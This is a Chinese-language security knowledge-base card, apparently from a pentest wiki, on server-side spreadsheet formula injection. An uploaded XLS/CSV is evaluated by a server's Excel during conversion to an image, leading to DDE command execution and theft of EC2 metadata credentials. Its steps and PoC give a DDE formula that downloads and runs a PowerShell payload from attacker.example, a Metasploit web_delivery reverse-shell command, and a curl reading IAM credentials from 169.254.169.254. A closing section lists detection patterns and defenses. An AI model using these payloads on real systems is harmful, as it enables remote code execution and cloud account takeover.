---
id: web-generic-spreadsheet-formula-injection-server-side-dde-rce-imds
title: 服务器端电子表格公式注入 → DDE 命令执行 → 云元数据凭据：上传 XLS/CSV 到「转图片」的文档转换服务，服务端 Excel 实时求值公式（=SUM(1,1)→2、=NOW() 返回当前时间），=cmd|…!A1 直接执行 PowerShell（无需受害者打开文件），取 shell 后读 EC2 元数据 URL 拿实例身份
type: scenario
domain: web
path: web/generic
technique: server-side-spreadsheet-formula-dde-command-exec-imds
tags:
- web
- formula-injection
- dde
- server-side
- excel
- csv-injection
- rce
- imds
- cloud-metadata
- file-upload
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1450
  verified_at: '2026-12-21T02:43:52+08:00'
  notes: 已对照原文核对：服务端 Excel 转图片时 =SUM(1,1)→2、=NOW() 实时求值、=cmd|…!A1 DDE 执行 PowerShell 载荷获取 shell、再用 EC2 元数据取实例身份，均与原文一致；落盘路径中的商业组件名已用 <converter> 占位；未复跑。
url: /docs/web/generic/web-generic-spreadsheet-formula-injection-server-side-dde-rce-imds/
draft: false
kb_aliases:
- 服务器端电子表格注入
- 服务器端 公式注入 DDE
- Excel 转图片 公式 求值
- =cmd| 服务器端 DDE RCE
- =SUM(1,1) 验证 公式求值
- =NOW() 实时 求值
- 上传表格 转换 触发 DDE
- 服务器端 公式注入 云元数据
---

## 一句话结论

当 Web 应用把用户上传的 XLS*/CSV 交给 Windows 主机上的 Excel 做「转图片」等文档转换时，公式在服务器端被实时求值：`=SUM(1,1)` 的转换结果图片里显示 2，`=NOW()` 直接返回当前时间戳；据此上传带 DDE 公式 `=cmd|'/c powershell.exe -w hidden …'!A1` 的表格即可在转换服务器上执行命令拿到 shell——全程没有受害者用 Excel「打开」文件；拿到 shell 后再访问 EC2 实例元数据 URL 取得该机器的云身份，进而控制云环境中的其他资产。

## 原理

- **服务器端转换 = 服务端 Excel 求值**：文中两个被测 Web 应用都在上传时用 Windows 主机上的 Excel 把 XLS*/CSV 文档转成图片。转换时 Excel 会解析并计算公式，而不是只读缓存值——作者先传 `=SUM(1,1)`，返回的图片里显示 2；再传 `=NOW()`，立即返回当前时间戳，证明是「实时求值」而非缓存结果。
- **DDE 公式在服务器端同样触发**：DDE 攻击原本是「受害者打开带 `=cmd|...` 公式的文档」的客户端问题；这里没有人打开文件，Excel 求值过程本身就触发公式。`=cmd|'<命令>'!A1` 中 `cmd|` 经 DDE 调起 cmd.exe 执行引号内命令，`!A1` 是 DDE 项；公式被求值即执行。
- **命令执行载荷**：用 Metasploit `exploit/multi/script/web_delivery` 生成的 PowerShell 下载执行载荷塞进 DDE 公式（`powershell.exe -w hidden $e=(New-Object System.Net.WebClient).DownloadString("http://<attacker>/shell.ps1"); powershell -e $e`），转换一触发就回连 shell。
- **打到云元数据**：文中用 shell 访问 EC2 实例元数据 URL（`169.254.169.254` 一类，如 `/latest/meta-data/iam/security-credentials/`）取该实例绑定的 IAM 角色临时凭据，以实例身份横向访问云环境其他资产。
- **本质**：把客户端文档漏洞（DDE 公式执行）搬到服务器端攻击面——只要服务端把上传文件交给 Excel 求值，就无需用户交互即可 RCE。
- **边界**：现代 Excel 对 DDE 的「外部内容」有安全提示/策略，是否成立取决于服务端 Excel 配置（自动化/无交互模式下的求值最为典型）。

## 触发条件

- 应用在上传后把 XLS*/CSV 交给服务器端 Excel（Windows 主机）做转换（转图片、转 PDF、生成预览等），且转换在无交互的自动化上下文中完成。
- 服务端 Excel 未禁用/未拦截 DDE 公式（未命中 DDE 安全策略），且转换主机可出站访问攻击者服务器（用于下载 PowerShell 载荷，若出口受限见关联卡）。
- 上传格式支持公式单元格（XLS* 或 CSV 导入）。
- 云主机绑有可从实例元数据读取的 IAM 角色，且元数据服务可达。

## 利用步骤

1. 探测：上传 `=SUM(1,1)` 的表格，看转换结果图片是否为 2；再传 `=NOW()` 看是否返回当前时间戳，确认服务器端实时求值。
2. 构造 DDE 公式单元格（用 Metasploit `exploit/multi/script/web_delivery` 生成 PowerShell 载荷）：
   ```
   =cmd|'/c powershell.exe -w hidden $e=(New-Object System.Net.WebClient).DownloadString("http://attacker.example/shell.ps1"); powershell -e $e'!A1
   ```
3. 上传该表格触发「转图片」→ 服务端 Excel 求值 → DDE 执行 → 回连拿到 shell。
4. 在 shell 内访问实例元数据（`169.254.169.254`）取 IAM 角色临时凭证，再用该身份访问云 API 控制其他资产。

## PoC

```text
# 单元格 A1 写入 DDE 公式（xlsx/csv 均可，按服务支持的格式）
=cmd|'/c powershell.exe -w hidden $e=(New-Object System.Net.WebClient).DownloadString("http://attacker.example/shell.ps1"); powershell -e $e'!A1

# 先验证服务端实时求值（转换结果图片里应显示 2 / 当前时间）
=SUM(1,1)
=NOW()
```

```bash
# 攻击者侧：Metasploit web_delivery 生成 PowerShell 下载执行载荷
msfconsole -q -x "use exploit/multi/script/web_delivery; set target 2; set PAYLOAD windows/x64/meterpreter/reverse_tcp; set LHOST attacker.example; run -j"

# 拿到 shell 后读云实例元数据
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

## 变体与关联

- 变体：转换端若是 LibreOffice 而非 Excel，则改走 WEBSERVICE/外部引用读本地文件再外带（见 `web-generic-formula-injection-libreoffice-webservice-file-oob-exfil`、`web-generic-file-inclusion-libreoffice-fods-webservice-cve-2018-6871-file-read`）。
- 变体：出口受限（HTTP/HTTPS 不通、仅 DNS 通）时的替代链——WEBSERVICE 探出口 → DDE 的 cmd 调 nslookup 走 DNS → PowerShell DNS shell → 链式 DDE 公式绕 255 字符上限，见 `web-generic-spreadsheet-formula-injection-server-side-dde-egress-restricted-dns-channel`。
- 关联：客户端 DDE 卡（`pentest-initial-access-excel-dde-cell-formula-command-exec`、`pentest-initial-access-csv-dde-formula-prefix-suffix-infix-obfuscation`、`pentest-initial-access-excel-dde-webdav-pyinstaller-falcon-bypass-reverse-shell` 等）是「钓鱼投递、受害者打开文档」场景；本卡是「服务器端转换服务求值、无需用户打开」的服务器端变体。
- 关联：云元数据凭据（169.254.169.254）的通用卡在 `cloud/metadata` 节点；本卡是从服务器端 RCE 到该入口的一条完整链。
- 关联：导出 Excel/CSV 未转义字段导致客户端公式注入 RCE 的 Web 侧入口见 `web-generic-csv-formula-injection-export-rce`。

## 检测与防御

- **检测**：对上传后转图片/PDF 的文档做公式扫描——以 `=` 开头的单元格、含 `cmd|`、`WEBSERVICE`、`IMPORT*`、`IMAGE`、`DDE`/`DdeExec`、`INFO(`、`CELL(` 的公式；转换服务主机上出现 Excel 派生 cmd.exe / powershell.exe 进程链（Excel → cmd → powershell）、访问 169.254.169.254、外连陌生域名；转换任务异常耗时/回连告警。
- **防御**：转换改用 LibreOffice 并禁用外链与宏/公式外部求值；把「解析/计算」与「渲染」隔离在无出网、无元数据访问的沙箱/容器里；云上启用 IMDSv2 或禁用实例元数据、限制元数据跳数（hop limit），转换主机不绑宽权限 IAM 角色；Windows 侧用组策略禁用 DDE 公式执行（Excel Trust Center 的 DDE 设置）；对上传文档做公式清洗（前置 `'`/改文本）。
